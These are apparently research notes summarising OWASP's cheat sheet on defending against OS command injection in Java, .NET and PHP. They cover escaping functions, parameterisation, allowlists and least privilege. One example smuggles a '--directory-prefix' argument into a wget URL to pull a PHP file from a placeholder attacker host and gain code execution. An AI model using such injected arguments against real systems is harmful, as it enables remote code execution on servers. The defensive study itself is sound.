# Extracted: OWASP OS Command Injection Defense Cheat Sheet
Source: 06-owasp-defense-cheat-sheet.md | https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html

- Vuln type / sub-variant: prevention + the "every OS command injection is also argument injection" framing.
- Target type: Java/.NET/PHP shell-out code.
- Recon signal (attacker inversion): separators escaped but a `-`/`--` value accepted = argument injection (`escape("--help")` -> `curl --help`).
- Root cause: command built from externally-influenced input; shell interpretation OR argv option parsing.
- Key facts: PHP escapeshellcmd FAILS (allows extra params - `wget --directory-prefix=..\temp $url` with `url=--directory-prefix=. http://attacker/malicious.php` -> override dir -> RCE); escapeshellarg wraps in quotes (one arg, safe-ish but still one argument). Java Runtime.exec(String) DEPRECATED since 18 (splits on whitespace -> argument injection); does NOT invoke a shell (metachars become literal params) unlike C system(); use ProcessBuilder/Runtime.exec(String[]). .NET UseShellExecute=false + ArgumentList; never cmd.exe/powershell/sh -c with untrusted input. curl `--` does NOT stop later transfers; add `--globoff`.
- Bypasses: n/a (defense).
- Impact: info disclosure -> RCE.
- Bounty: n/a.
- Lesson: layered defense - (1) avoid OS commands (native APIs); (2) escapeshellarg not escapeshellcmd; (3) parameterization + allowlist (commands against a list; args via `^[a-z0-9]{3,10}$` no metachars `& | ; $ > < \` \ ! ' " ( )`); least privilege. Semgrep: documentbuilderfactory-... rules don't apply here, but taint rules do.
